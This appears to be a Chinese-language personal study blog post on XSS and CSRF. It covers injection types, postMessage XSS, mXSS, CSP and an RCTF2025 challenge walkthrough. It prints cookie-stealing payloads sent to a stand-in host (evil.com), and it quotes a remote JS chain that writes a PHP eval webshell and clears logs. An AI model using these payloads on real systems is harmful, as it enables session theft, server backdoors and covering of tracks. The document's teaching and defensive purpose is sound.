---
title: "Weber 的自我修养 Ⅵ：XSS 篇"
date: 2026-11-30T20:10:00+08:00
lastmod: 2026-11-30T20:10:00+08:00
draft: false
description: "XSS 篇：三种类型与注入点判断、PDF/SVG 等姿势、PostMessage XSS、mXSS、UXSS、打 cookie 与远程 JS 数据提交、CSP 与 RCTF2025 author 题分析、CSRF 区分与防御"
tags: ["Web安全", "XSS"]
categories: ["技术笔记"]
---

# 前言

一个Web狗的自我修养

{{< alert "lightbulb" >}}
学了这么久了,也有一年了,浑浑噩噩的,抽课余时间学.还是很菜.又到了找班上的年纪.在此发现对于web的学习或者说对于整个安全方向的学习,我着相了,为什么这么说呢.我总是想着从基础一步一步堆上去,但殊不知基础这个东西太广泛我觉得应该是遇到一个去学一个,在学某个点的途中一定有你还不知道的其他点就tm跟goto一样再点进去看接着学.看多了就记住了.
{{< /alert >}}

# XSS

XSS分三种，反射，存储，DOM类型.反射型就不多说了一次性的非持续性的，`<script>alert(1)</script>`传进去就只有一次并没有存储，存储型的也就是顾名思义比如评论区，入库了过后每次渲染都会触发危害更大。DOM 型和反射型类似也不存储，区别在于它是前端 JS 在操作 DOM 时把不可信数据插进了页面。主要思想在于数据的传输和处理，比如说什么也不处理的数据入库后原封不动的在前端渲染那就没说的，XSS主要就是发生在有用户交互的地方，输入可控的地方（这基本是所有注入的前提吧）。更多的我们会基于功能去看到底是什么注入，比如说评论区这种，常规的开发的思路就是客户端输入一个东西然后存储数据库然后前端渲染，首先我最先想到的是三个注入分别是sql，XSS，SSTI首先他要过库我们合理猜测可能有SQL注入，其次XSS因为有前端渲染环节用户交互，然后就是SSTI因为这种他其实相对构造没变有可能有模板引擎渲染。当然这个还是要具体靠实际说话。

## 一些其他的姿势

XSS还可以有其他的姿势比如PDFXSS，xml的，SVG的，HTML的等等。这些一般就是可以用来打upload，但是好像很多SRC都不收这种上传的特别是pdf的，xml和svg的html的要收。还有就是swf的也就是xss靶场的后面打的flah的xss，这个现在由于flash基本见不到所以就只提一嘴。众测有些会收这种，这个也很好搞让豆包生成一个就行惹。

### Postmessage XSS

来看这样一个场景，发送方和接收方

```html
<script>
        function openChild() {
            child = window.open('receive.html', 'popup', 'height=300px, width=300px');
        }//发送然后开子窗口接收子窗口就是receive.html
        
        function sendMessage() {
            //发送的数据内容
            let msg = { content: "xss" };
            //发送消息到任意目标源*
            child.postMessage(msg, '*');
        }
</script>

==============================================================================================
//receive.html里面这样写
<script>
        //添加事件监控消息
        window.addEventListener("message", (event) => {
            let txt = document.getElementById("msg");
            //接收传输过来的变量数据
            txt.value = `接收到的消息为：${event.data.content}`;
        });
</script>
```

可以看到接收方 receive.html 并没有校验消息来源，同源策略打个比方`postMessage` 本来就是为跨源通信设计的：`*que.edu.cn` 给自己发是同源，给 `peik***.edu.cn` 发也一样能发出去，关键不在发送端，而是接收方的 `targetOrigin` 和校验，常见的来源校验思路有校验 `Origin`、`Referer` 这类请求头（`X-Forwarded-For` 是客户端 IP 头，跟同源判断没关系），当然也可能是自定义请求头以及这个地方的`child.postMessage(msg, '*')`后面这个参数`targetOrigin`这里的 `targetOrigin` 是发送方对接收方的限制，并不是接收方对发送方的身份验证。总的来说看两个东西，首先是可控输入和输出是否被HTML实体化，然后就是接收方的行为是什么他究竟把未知来源或者可绕过的比如origin=="trusted.com"的信息做了什么事如果是innerHTML或者当成js代码执行或者不过滤直接插入都会导致XSS这本质上是DOM型XSS的一种。看一个简单的校验场景

```js
if (event.origin === "https://trusted.com") {
    document.body.innerHTML = event.data.content;
}
```

这种情况就是简单的校验场景，而且这里的event.origin并不是HTTP包里面的Origin字段。

### mXSS

原理我也没有深究，常见的情况就是，有些应用会对网页做预览功能，这个渲染的过程可能恢复已经被实体化的js代码。比如在某些内容编辑页面写下payload`<img src = x onerror=alert('x')>`然后在编辑页面是正常的没有被触发的但是你把这个编辑页发给别人的时候他可能从某飞机，绿泡泡，企鹅打开的时候有预览功能，预览的时候就造成了xss弹窗。实例：某易大神的内容编辑预览页面就会直接执行js代码但是人家不收，预览页面可以直接发网址出去。但是可能由于是预览别人不收吧也有可能是预览没入库他们也不收反射型的，没仔细看当时，只有算求。

### UXSS

https://www.freebuf.com/articles/web/445949.html 这个真仅了解一下吧，也许和浏览器内核相关我也没研究这些。

## Cookie

要说XSS的价值和在CTF比赛或者说现在的厂商对这个漏洞的容忍度就要说到利用这个方式进行Cookie的窃取导致的身份伪造等一系列的问题。示例payload如下

```js
<script>
document.location="http://www.evil.com/cookie.asp?cookie="+document.cookie
new Image().src="http://www.evil.com/cookie.asp?cookie="+document.cookie
</script>
<img src=x onerror="new Image().src='http://www.evil.com/cookie.asp?cookie='+document.cookie">
```

把 evil.com 换成 XSS 平台或者 webhook.site 的地址也是可以的。这种情况还要看实际网站的校验点是什么如果只校验cookie那不就拿下了吗。

## 数据提交

这个更多的是远程文件加载，比如我们已经测试出了XSS，如何去进一步危害提升呢？这里找到一篇文章https://www.cnblogs.com/HalfwayMousie/p/19101461#2xss%E8%B7%A8%E7%AB%99-%E6%94%BB%E5%87%BB%E5%88%A9%E7%94%A8-%E6%95%B0%E6%8D%AE%E6%8F%90%E4%BA%A4 以这篇文章中的例子来说

```js
function poc(){
  $.get('/service/app/tasks.php?type=task_list',{},function(data){
    var id=data.data[0].ID;
    $.post('/service/app/tasks.php?type=exec_task',{
      tid:id
    },function(res2){
        $.post('/service/app/log.php?type=clearlog',{
            
        },function(res3){},"json");
        
      
    },"json");
  },"json");
}
function save(){
  var data=new Object();
  data.task_id="";
  data.title="test";
  data.exec_cycle="1";
  data.week="1";
  data.day="3";
  data.hour="14";
  data.minute = "20";
  data.shell='echo "<?php @eval($_POST[123]);?>" >D:/xp.cn/www/wwwroot/admin/localhost_80/wwwroot/1.php';
  $.post('/service/app/tasks.php?type=save_shell',data,function(res){
    poc();
  },'json');
}
save();
```

这是挂载的远程JS代码然后通过已经确定的XSS漏洞的点使用`<script src=www.evil.com/shell.js></script>`来触发，当然这篇文章中使用的前提是他的站点执行者是站点的admin已经拥有执行权限，然后在服务器上的执行权限应该对`D:/xp.cn/www/wwwroot/admin/localhost_80/wwwroot/1.php`拥有写的权限说白了就是执行点是admin那个地方，然后起站点服务的是对你要写的路径有权限的用户欸嘿但是这是个 Windows 服务器哈，也许是 IIS。当然也可以不挂载，在没有设置CSP的情况下可以直接`<img onerror=<那一串js代码>>`也可以搞但是这样其实更像是RCE哈。看了大佬的文章写的挺好的后面还展示了钓鱼和溯源，这个还是后面学了再说吧咱。

## CSP

内容安全策略（Content Security Policy, CSP）是一种用于防止跨站脚本攻击（XSS）等安全威胁的机制。它通过定义哪些资源可以被加载和执行来限制页面的行为。简单的来说就是CSP会给你的响应包添加响应头`Content-Security-Policy`就是CSP的header字段。下面是一些常见的策略和防护方式

```tex
这些指令可以与特定的源（例如域名、协议、端口）一起使用，也可以使用通配符（*）来表示所有来源。

default-src: 指定默认允许加载的资源类型和来源。
script-src: 限制JavaScript脚本的来源。
style-src: 限制CSS样式表的来源。
img-src: 限制图片的来源。
connect-src: 限制XMLHttpRequest和WebSocket的来源。
font-src: 限制字体的来源。
object-src: 限制object、embed、applet等插件的来源。
media-src: 限制音频、视频等媒体资源的来源。
frame-src: 限制iframe的来源。
child-src: 限制子窗口的来源，包括iframe、web worker、embed等。
form-action: 限制表单提交的目标地址。
sandbox: 限制iframe中的脚本和插件的执行权限。
base-uri: 限制base标签的目标地址。
report-uri: 指定违规报告的URL。

CSP策略指令包含一些关键词，这些关键词用于指定资源的类型和来源。

self: 表示当前网站的源，也就是只允许从同一域名加载资源。
none: 表示不允许加载任何资源。
unsafe-inline: 表示允许内联脚本、样式表等，但存在安全风险。
unsafe-eval: 表示允许使用eval()函数执行代码，但存在安全风险。
strict-dynamic: 表示允许通过nonce或hash机制执行动态脚本，但不允许其他方式的动态脚本。
nonce-xxxx: 表示允许执行指定的nonce值所对应的脚本，用于限制内联脚本的来源。
hash-xxxx: 表示允许执行指定的哈希值所对应的脚本，用于限制外部脚本的来源。
data: 表示允许加载 data URI 格式的资源。
blob: 表示允许加载 blob URL 格式的资源。
mediastream: 表示允许加载 mediastream 格式的资源。
```

示例的CSP策略`Content-Security-Policy: default-src 'self'; img-src 'self' data:;`。在代码中设置的体现一般是meta标签当然也有可能是写header。

```html
<meta http-equiv="Content-Security-Policy" content="default-src 'self';">
Content-Security-Policy: default-src 'self';//对应的请求头
```

这个的意思是只允许请求加载自己本身的资源。当然有的时候CSP用不好也是一种问题，我们以RCTF2025的author这个题来简单分析一下。当时没做出来现在一看也还好。先来说大概的场景，是一个博客站的场景然后有一个bot模拟审批文章内容，我们的目标是获取bot的cookie。

![image-20261126135354366](image-20261126135354366.png)

xss-shield.js几乎把直接从写文章的地方去绕过打DOM防完了所以直接想在写的时候绕过几乎不可能，在写文章的地方打XSS就很困难，最后bot的行为是去读我们写的文章。在header中可以看到

![image-20261126140423066](image-20261126140423066.png)

content没有被引号包裹因此这里名字其实没有被当作字符串处理反而是直接echo出来的header只加载了csrf.js没有加载其他的js文件，名字我们是可控的，我们自己注册一个名字然后想办法把这个meta标签搞成我们想要的就行了。只需要让写文章的页面不加载xss-shield.js就可以了。article.js是正常的逻辑所以这个需要加载相反。

```js
<script src="/assets/js/purify.min.js"></script>
<script src="/assets/js/xss-shield.js"></script>
```

这两个东西就不需要加载呗那我们的思路就是让它只加载article.js就可以了想办法让meta标签变成

```html
<meta name="author" content=<?php echo $pageAuthor; ?>> //原来的

<meta http-equiv="Content-Security-Policy" content="script-src http://127.0.0.1:8081/assets/js/article.js;">//我们想要的
```

然后就是继续跟踪用户名这个参数看他的执行过程，发现他过了一道HTML实体化但是这里真正的问题在于

![image-20261126142530664](image-20261126142530664.png)

它已经过了一次双引号内部无法再使用单引号。所以给出的解决方案才是使用`script-src-elem`因此payload如下

```js
'script-src-elem http://127.0.0.1:8081/assets/js/article.js ' http-equiv=content-security-policy
```

后面就是正常流程这里就不说了。最终我们实际得到的meta标签长这个样子

```js
<meta name="author" content='script-src-elem http://127.0.0.1:8081/assets/js/article.js ' http-equiv=content-security-policy>
```

相比之下httponly的防范就要差劲很多,httponly只限制了你去获取cookie并没有限制js代码的加载，相比之下就鸡肋很多而且越来越多的网站现在都不仅仅校验cookie了吧。httponly也是直接就可以看到的![image-20261126145707667](image-20261126145707667.png)

比如deepseek就没有开启至于防范XSS，我们直接把 RCTF2025 的 xss-shield.js 拉下来改改用或者直接让 AI 大人给你搓一个不就好了吗。

## 绕过

https://xz.aliyun.com/news/3699 可以看这些总结自己记忆几个常用的像a标签，svg，img之类的。

## CSRF

跨站请求伪造，注意和后面的SSRF区分

这个怎么去理解它呢，很好理解，比如你去A面馆点了一碗面你要拿到B面馆去吃，这个类似行为就叫CSRF。你比如说有个操作你只能在A站点完成但是你从B站点完成了对A站点的操作就叫跨站请求伪造。这种测的时候正常SRC不收录，众测不清楚，银行众测应该会有。还有就是我们之前提到的HTTP请求头和这些的关系，其实大多数站点都不管这个因为没必要，想那些核心的操作是肯定会鉴权的，但是可能有时候你思路一波是吧万一呢我们说。常规的防御思路就是同源策略，检测referer请求头，看请求从哪个地方发来的。绕过的方案：抓包修改请求头，钓鱼诱导同源的管理员帮你触发，有些网站会有沙箱的代码执行，可以尝试写可执行的代码自己触发。现在的网站的防范策略一般都是CSRF_token搭配同源策略。csrf_token抓个包就可以看到，一般是由服务器生成的一个随机值，确保每个请求数据包的唯一性，其实常见的绕过方法就是复用，然后就是删掉和置空这三个是常见的过校验的手段。当然其实一般也不会在csrf_token上去做文章。真要搞的话就去目标站点抓一个请求包然后生成csrf的payload(可以用bp的插件)然后更改发包的源看有没有或者搭建影子站去模拟数据包。

## 补充

XSS 篇还有几个没展开的点这里带一下：

- **防御三板斧**：输出编码（HTML 上下文用实体化，JS 上下文用 `\x`/`\u` 编码，URL 上下文用 encodeURIComponent，编码要跟上下文走而不是无脑转）、HttpOnly、CSP。三者是叠加关系，少一个就留一个口子。
- **DOM XSS 的常见 sink**：`innerHTML`、`document.write`、`location.href/jump`、`eval`、`setTimeout` 接字符串，审计时全局搜这些点比找输入点快，输入点和 sink 连起来的路径就是利用链。
- **打不到 cookie 的时候**：目标设了 HttpOnly，偷 cookie 这条路就废了，但 XSS 本身还能以用户身份发请求（配合 CSRF 打后台）、做键盘记录、钓凭证、改页面做钓鱼，别吊死在 cookie 上。
- **BeEF**：把打到的 XSS 挂上去就能持久控制浏览器（hook 每次页面跳转都在），CTF 里演示 XSS 危害很好用，实战慎用动静大。
- **CSP 的 nonce 和 strict-dynamic**：`script-src 'nonce-xxx' 'strict-dynamic'` 是现在主流的 CSP 写法，老的"域名白名单"式 CSP 在有 JSONP 或者可控上传的站上基本等于没有。